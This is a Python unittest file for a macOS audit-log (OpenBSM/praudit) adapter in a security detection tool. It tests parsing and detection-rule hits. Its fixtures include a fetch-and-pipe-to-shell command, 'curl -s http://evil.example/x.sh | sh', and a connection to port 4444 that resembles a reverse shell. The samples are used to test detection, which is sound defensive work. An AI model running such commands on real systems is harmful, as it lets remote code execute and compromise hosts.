# -*- coding: utf-8 -*-
"""adapters/macos 的单元测试（标准库 unittest，任何平台都能跑）。

样本使用 ``praudit`` / OpenBSM 风格的自洽记录行（不经真实 macOS），覆盖：
execve 聚合、参数数组、open/path、connect/端口、时间戳解析、畸形行跳过、
``act()`` 干跑与 ``dry_run=False`` 拒绝、``verify()`` 结构，
以及"样例 → Event → core.rules.evaluate 命中 R3/R6"的端到端断言。

运行：python -m unittest discover -s tests -p "test_*.py"
"""
import hashlib
import io
import json
import os
import shutil
import sys
import tempfile
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

import adapters.macos as macos_pkg
from adapters.macos import openbsm, MacOSAdapter
from core import rules

# ---------------------------------------------------------------- 固定样本
# 说明：以下为 praudit 风格的**自洽样例**（header 17 段 + 逐行 token），
# 不依赖本机 OpenBSM，因此在 Windows CI 上也能验证解析逻辑。
# header 字段位置：header,记录长度,版本,事件名,修饰符,时间,毫秒,终端,用户,组,pid,
#                  session id,audit id,IP,text,状态,返回码

SAMPLE_EXECVE_REF = [
    'header,133,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec, '
    'login,root,root,1234,1000,0,0.0.0.0,text,success,0',
    'argument,0,0x00000000,execve',
    'path,/bin/zsh',
    'attribute,100555,root,wheel,0,0,0',
]

SAMPLE_EXECVE_CURL = [
    'header,218,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec, '
    'login,root,root,1234,1000,0,0.0.0.0,text,success,0',
    'argument,0,0x00000000,zsh',
    'argument,1,0x00000000,-c',
    'argument,2,0x00000000,curl -s http://evil.example/x.sh | sh',
    'path,/bin/zsh',
    'attribute,100555,root,wheel,0,0,0',
    'return,success,0',
    'trailer,218',
]

SAMPLE_OPEN = [
    'header,152,11,open(2),0,Wed Nov  6 16:00:05 2026, + 42 msec, '
    'login,root,root,2234,1000,0,0.0.0.0,text,success,0',
    'argument,0,0x00000000,0x0202',
    'path,/tmp/aegis-evil.sh',
    'attribute,100644,root,wheel,0,0,0',
    'return,success,0',
    'trailer,152',
]

SAMPLE_CONNECT = [
    'header,151,11,connect(2),0,Wed Nov  6 16:00:10 2026, + 7 msec, '
    'login,root,wheel,3234,1000,0,0.0.0.0,text,success,0',
    'socket-inet,2,4444,203.0.113.7',
    'return,success,0',
    'trailer,151',
]

#: 文档 ``docs/platforms/macos.md`` 第 9 节展示的样例（三段记录按顺序拼接）
DOC_SAMPLE_LINES = SAMPLE_EXECVE_CURL + SAMPLE_OPEN + SAMPLE_CONNECT
#: 上述样例按 UTF-8、``\\n`` 连接后的 sha256（不含结尾换行）
DOC_SAMPLE_DIGEST = '12a333fbb111aa9e1d85717dd5281e44ddf9550ef78c1ea42a1f40111b718592'


def header(event='execve(2)', ts='Wed Nov  6 16:00:00 2026', msec='+ 123 msec',
           pid=1234, user='root', group='root', status='success', retval=0):
    """构造一行 praudit header（便于各用例微调时间/pid）。"""
    return ('header,133,11,%s,0,%s, %s, login,%s,%s,%d,1000,0,0.0.0.0,text,%s,%d'
            % (event, ts, msec, user, group, pid, status, retval))


# ================================================================ 时间戳
class ParseTimestampTest(unittest.TestCase):
    def test_ctime_with_double_space(self):
        # praudit 的 ctime 形式：日小于 10 时是双空格
        self.assertEqual(openbsm.parse_timestamp('Wed Nov  6 16:00:00 2026', '+ 123 msec'),
                         '2026-11-06T16:00:00.123+00:00')

    def test_zero_msec(self):
        self.assertEqual(openbsm.parse_timestamp('Thu Dec 31 23:59:59 2026', '+ 0 msec'),
                         '2026-12-31T23:59:59.000+00:00')

    def test_msec_only_number_accepted(self):
        self.assertEqual(openbsm.parse_timestamp('Wed Nov  6 16:00:00 2026', 7),
                         '2026-11-06T16:00:00.007+00:00')

    def test_invalid_returns_raw(self):
        self.assertEqual(openbsm.parse_timestamp('not-a-time'), 'not-a-time')
        self.assertEqual(openbsm.parse_timestamp(''), '')

    def test_epoch_fallback(self):
        self.assertTrue(openbsm.parse_timestamp('1700000000')
                        .startswith('2023-11-14T22:13:20'))


# ================================================================ 记录解析
class ParseRecordsTest(unittest.TestCase):
    def test_record_boundaries(self):
        records = openbsm.parse_records(SAMPLE_EXECVE_REF + SAMPLE_OPEN)
        self.assertEqual(len(records), 2)
        self.assertEqual(records[0].event, 'execve(2)')
        self.assertEqual(records[0].pid, 1234)
        self.assertEqual(records[1].event, 'open(2)')
        self.assertEqual(records[1].pid, 2234)
        self.assertEqual([name for name, _ in records[0].tokens],
                         ['argument', 'path', 'attribute'])

    def test_malformed_lines_skipped(self):
        lines = (['garbage line without commas', 'argument,0,0x1,orphan']
                 + SAMPLE_EXECVE_REF
                 + ['header,too,few', 'path,/should-not-leak']
                 + SAMPLE_OPEN)
        events = openbsm.parse_events(lines, host='h')
        self.assertEqual(len(events), 2)
        self.assertEqual([event.event_type for event in events],
                         ['process_create', 'file_create'])
        # 畸形 header 之后的 token 不应混进上一条记录
        self.assertNotIn('/should-not-leak', events[0].target.get('path', ''))

    def test_unknown_token_ignored(self):
        lines = [header()] + ['mystery-token,1,2,3', 'path,/bin/zsh']
        events = openbsm.parse_events(lines)
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].target['path'], '/bin/zsh')

    def test_blank_and_comment_lines_skipped(self):
        lines = ['', '   ', '# a comment'] + SAMPLE_EXECVE_REF
        events = openbsm.parse_events(lines)
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].process.name, 'zsh')


# ================================================================ execve
class ExecveEventTest(unittest.TestCase):
    def test_reference_sample_fields(self):
        events = openbsm.parse_events(SAMPLE_EXECVE_REF, host='mac-1')
        self.assertEqual(len(events), 1)
        event = events[0]
        self.assertEqual(event.event_type, 'process_create')
        self.assertEqual(event.os, 'macos')
        self.assertEqual(event.host, 'mac-1')
        self.assertEqual(event.ts, '2026-11-06T16:00:00.123+00:00')
        self.assertEqual(event.process.name, 'zsh')
        self.assertEqual(event.process.path, '/bin/zsh')
        self.assertEqual(event.process.pid, 1234)
        self.assertEqual(event.command_line, 'execve')
        self.assertEqual(event.target['path'], '/bin/zsh')
        self.assertEqual(event.target['mode'], '100555')
        self.assertEqual(event.raw_source, 'openbsm:execve(2)')
        self.assertIn('execve(2)', event.raw_id)

    def test_arguments_sorted_by_index(self):
        lines = ([header()] + ['argument,2,0x0,third', 'argument,0,0x0,first',
                               'argument,1,0x0,second', 'path,/bin/zsh'])
        event = openbsm.parse_events(lines)[0]
        self.assertEqual(event.process.name, 'zsh')
        self.assertEqual(event.command_line, 'first second third')

    def test_argument_with_spaces_is_quoted(self):
        events = openbsm.parse_events(SAMPLE_EXECVE_CURL)
        event = events[0]
        self.assertEqual(event.process.name, 'zsh')
        self.assertIn("'curl -s http://evil.example/x.sh | sh'", event.command_line)

    def test_argument_text_with_commas_preserved(self):
        lines = ([header()] + ['argument,0,0x0,curl',
                               'argument,1,0x0,http://a.example/x?y=1,z=2',
                               'path,/usr/bin/curl'])
        event = openbsm.parse_events(lines)[0]
        self.assertIn('y=1,z=2', event.command_line)

    def test_missing_path_uses_argv0(self):
        lines = [header()] + ['argument,0,0x0,zsh']
        event = openbsm.parse_events(lines)[0]
        self.assertEqual(event.process.name, 'zsh')
        self.assertEqual(event.process.path, '')

    def test_no_argument_leaves_command_line_empty(self):
        events = openbsm.parse_events([header(), 'path,/usr/bin/true'])
        self.assertEqual(events[0].process.name, 'true')
        self.assertEqual(events[0].command_line, '')


# ================================================================ open
class OpenEventTest(unittest.TestCase):
    def test_open_with_ocreat_is_file_create(self):
        event = openbsm.parse_events(SAMPLE_OPEN)[0]
        self.assertEqual(event.event_type, 'file_create')
        self.assertEqual(event.target['path'], '/tmp/aegis-evil.sh')
        self.assertEqual(event.target['flags'], '0x202')
        self.assertEqual(event.target['mode'], '100644')
        self.assertEqual(event.process.pid, 2234)
        # open 事件没有进程镜像信息，不应伪造
        self.assertEqual(event.process.name, '')
        self.assertEqual(event.process.path, '')
        self.assertEqual(event.command_line, '')

    def test_open_for_read_is_other(self):
        lines = ([header(event='open(2)')] + ['argument,0,0x0,0x0000',
                                             'path,/etc/hosts'])
        event = openbsm.parse_events(lines)[0]
        self.assertEqual(event.event_type, 'other')
        self.assertEqual(event.target['path'], '/etc/hosts')

    def test_open_without_flags_is_other(self):
        lines = [header(event='open(2)'), 'path,/etc/passwd']
        event = openbsm.parse_events(lines)[0]
        self.assertEqual(event.event_type, 'other')
        self.assertEqual(event.target['path'], '/etc/passwd')

    def test_open_extended_with_ocreat_trunc(self):
        lines = ([header(event='open_extended(2)')]
                 + ['argument,0,0x0,0x0602', 'path,/tmp/w.sh'])
        event = openbsm.parse_events(lines)[0]
        self.assertEqual(event.event_type, 'file_create')
        self.assertEqual(event.target['flags'], '0x602')


# ================================================================ connect
class ConnectEventTest(unittest.TestCase):
    def test_connect_socket_inet(self):
        event = openbsm.parse_events(SAMPLE_CONNECT)[0]
        self.assertEqual(event.event_type, 'network_connect')
        self.assertEqual(event.target['host'], '203.0.113.7')
        self.assertEqual(event.target['port'], 4444)
        self.assertEqual(event.target['family'], 'ipv4')
        self.assertEqual(event.target['saddr'], '2,4444,203.0.113.7')
        self.assertEqual(event.process.pid, 3234)
        self.assertEqual(event.raw_source, 'openbsm:connect(2)')

    def test_socket_field_order_tolerated(self):
        # 部分 praudit 版本/导出工具把地址写在端口前面：按类型识别而不是固定下标
        lines = [header(event='connect(2)'), 'socket-inet,2,203.0.113.7,4444']
        event = openbsm.parse_events(lines)[0]
        self.assertEqual(event.target['host'], '203.0.113.7')
        self.assertEqual(event.target['port'], 4444)

    def test_connect_ipv6(self):
        lines = [header(event='connect(2)'), 'socket-inet6,30,443,2001:db8::1']
        event = openbsm.parse_events(lines)[0]
        self.assertEqual(event.target['family'], 'ipv6')
        self.assertEqual(event.target['host'], '2001:db8::1')
        self.assertEqual(event.target['port'], 443)

    def test_connect_without_socket_token(self):
        event = openbsm.parse_events([header(event='connect(2)')])[0]
        self.assertEqual(event.event_type, 'network_connect')
        self.assertNotIn('port', event.target)
        self.assertNotIn('host', event.target)

    def test_garbage_socket_token_tolerated(self):
        lines = [header(event='connect(2)'), 'socket-inet,not,an,address']
        event = openbsm.parse_events(lines)[0]
        self.assertEqual(event.target['family'], 'unknown')
        self.assertNotIn('port', event.target)


# ================================================================ praudit -l 单行
class InlineRecordTest(unittest.TestCase):
    def test_single_line_record(self):
        line = ','.join([
            'header,218,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec, '
            'login,root,root,1234,1000,0,0.0.0.0,text,success,0',
            'argument,0,0x00000000,zsh',
            'argument,1,0x00000000,-c',
            'argument,2,0x00000000,id',
            'path,/bin/zsh',
            'attribute,100555,root,wheel,0,0,0',
            'return,success,0',
            'trailer,218',
        ])
        events = openbsm.parse_events([line])
        self.assertEqual(len(events), 1)
        event = events[0]
        self.assertEqual(event.event_type, 'process_create')
        self.assertEqual(event.process.name, 'zsh')
        self.assertIn('-c id', event.command_line)
        self.assertEqual(event.target['path'], '/bin/zsh')

    def test_header_only_line(self):
        events = openbsm.parse_events([header()])
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].event_type, 'process_create')
        self.assertEqual(events[0].command_line, '')


# ================================================================ 规则命中
class RulesHitTest(unittest.TestCase):
    def test_curl_execve_hits_r3(self):
        events = openbsm.parse_events(SAMPLE_EXECVE_CURL)
        alerts = rules.evaluate_all(events)
        self.assertIn('R3', [alert.rule for alert in alerts])

    def test_connect_4444_hits_r6(self):
        events = openbsm.parse_events(SAMPLE_CONNECT)
        alerts = rules.evaluate_all(events)
        self.assertIn('R6', [alert.rule for alert in alerts])

    def test_connect_443_no_r6(self):
        lines = [header(event='connect(2)'), 'socket-inet,2,443,203.0.113.7']
        self.assertEqual(rules.evaluate_all(openbsm.parse_events(lines)), [])


# ================================================================ 样例 digest
class SampleDigestTest(unittest.TestCase):
    def test_documented_sample_digest_matches(self):
        text = '\n'.join(DOC_SAMPLE_LINES).encode('utf-8')
        digest = hashlib.sha256(text).hexdigest()
        self.assertEqual(digest, DOC_SAMPLE_DIGEST,
                         'docs/platforms/macos.md 的样例 digest 与测试样例不一致')


# ================================================================ 适配器
class MacOSAdapterTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='aegis-macos-adapter-')

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _write_sample(self):
        path = os.path.join(self.tmp, 'praudit.log')
        with io.open(path, 'w', encoding='utf-8', newline='\n') as handle:
            handle.write('\n'.join(DOC_SAMPLE_LINES) + '\n')
        return path

    def test_metadata(self):
        adapter = MacOSAdapter()
        self.assertEqual(adapter.name, 'macos')
        self.assertEqual(adapter.tier, 2)
        self.assertIn('/var/audit', adapter.log_path)

    def test_collect_replay_text_file(self):
        path = self._write_sample()
        events = MacOSAdapter(host='mac-test').collect(path)
        self.assertEqual(len(events), 3)
        self.assertEqual([event.event_type for event in events],
                         ['process_create', 'file_create', 'network_connect'])
        self.assertTrue(all(event.host == 'mac-test' for event in events))

    def test_collect_missing_explicit_path(self):
        adapter = MacOSAdapter()
        missing = os.path.join(self.tmp, 'nope.log')
        self.assertEqual(adapter.collect(missing), [])
        self.assertIn('不存在', adapter.last_error)

    def test_collect_from_stdin_pipe(self):
        adapter = MacOSAdapter()
        text = '\n'.join(SAMPLE_EXECVE_REF) + '\n'
        with mock.patch('sys.stdin', io.StringIO(text)):
            events = adapter.collect('-')
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].event_type, 'process_create')

    def test_collect_since_filter(self):
        path = self._write_sample()
        events = MacOSAdapter(host='h').collect(path, since='2026-11-06T16:00:05+00:00')
        self.assertEqual([event.event_type for event in events],
                         ['file_create', 'network_connect'])

    def test_collect_limit(self):
        path = self._write_sample()
        events = MacOSAdapter(host='h').collect(path, limit=2)
        self.assertEqual(len(events), 2)

    def test_collect_binary_without_praudit(self):
        path = os.path.join(self.tmp, 'audit.log')
        with open(path, 'wb') as handle:
            handle.write(b'BSM\x00\x00\x00binary')
        adapter = MacOSAdapter(log_path=path)
        with mock.patch('adapters.macos.adapter.shutil.which', return_value=None):
            self.assertEqual(adapter.collect(path), [])
        self.assertIn('praudit', adapter.last_error)

    def test_act_dry_run_all_actions(self):
        adapter = MacOSAdapter()
        for action in ('stop_service', 'quarantine_file', 'block_process', 'whitelist'):
            result = adapter.act(action, {'pid': 1234})
            self.assertTrue(result['dry_run'])
            self.assertEqual(result['commands'], [])
            self.assertEqual(result['tier'], 2)
            self.assertTrue(result['read_only'])
            self.assertIn('Tier 2', result['note'])

    def test_act_never_calls_subprocess(self):
        with mock.patch('adapters.macos.adapter.subprocess.run') as runner:
            result = MacOSAdapter().act('block_process', {'pid': 1234})
        runner.assert_not_called()
        self.assertTrue(result['dry_run'])

    def test_act_dry_run_false_raises(self):
        adapter = MacOSAdapter()
        with self.assertRaises(NotImplementedError):
            adapter.act('block_process', {'pid': 1234}, dry_run=False)
        with self.assertRaises(NotImplementedError):
            adapter.act('any_action', dry_run=False)

    def test_act_result_json_serializable(self):
        result = MacOSAdapter().act('whitelist', {'path': '/opt/app/bin/x'})
        json.loads(json.dumps(result, ensure_ascii=False))

    def test_verify_structure(self):
        info = MacOSAdapter().verify()
        for key in ('available', 'source', 'tier', 'note', 'os', 'praudit',
                    'audit_dir', 'log_path', 'log_exists', 'esf',
                    'unified_log_implemented', 'auto_response'):
            self.assertIn(key, info)
        self.assertIsInstance(info['available'], bool)
        self.assertEqual(info['source'], 'openbsm')
        self.assertEqual(info['tier'], 2)
        self.assertTrue(info['read_only'])
        self.assertIsInstance(info['note'], str)
        self.assertTrue(info['note'])
        self.assertEqual(info['os'], sys.platform)
        self.assertEqual(info['esf'], 'unavailable')
        self.assertFalse(info['unified_log_implemented'])
        self.assertFalse(info['auto_response'])

    def test_verify_available_false_on_non_macos(self):
        if sys.platform == 'darwin':
            self.skipTest('本用例只断言非 macOS 开发机的预期结果')
        info = MacOSAdapter().verify()
        self.assertFalse(info['available'])
        self.assertFalse(MacOSAdapter().available())

    def test_verify_detects_existing_log_file(self):
        path = self._write_sample()
        info = MacOSAdapter(log_path=path).verify()
        self.assertTrue(info['log_exists'])
        self.assertEqual(info['log_path'], path)
        if sys.platform != 'darwin':
            self.assertFalse(info['available'])


# ================================================================ 包导出
class PackageExportTest(unittest.TestCase):
    def test_public_exports(self):
        for name in ('MacOSAdapter', 'DEFAULT_AUDIT_DIR', 'DEFAULT_AUDIT_LOG',
                     'AuditRecord', 'parse_events', 'parse_records', 'parse_socket',
                     'parse_text', 'parse_timestamp'):
            self.assertTrue(hasattr(macos_pkg, name), '缺少导出：%s' % name)
        self.assertEqual(macos_pkg.MacOSAdapter.name, 'macos')
        self.assertEqual(macos_pkg.MacOSAdapter.tier, 2)


if __name__ == '__main__':
    unittest.main(verbosity=2)
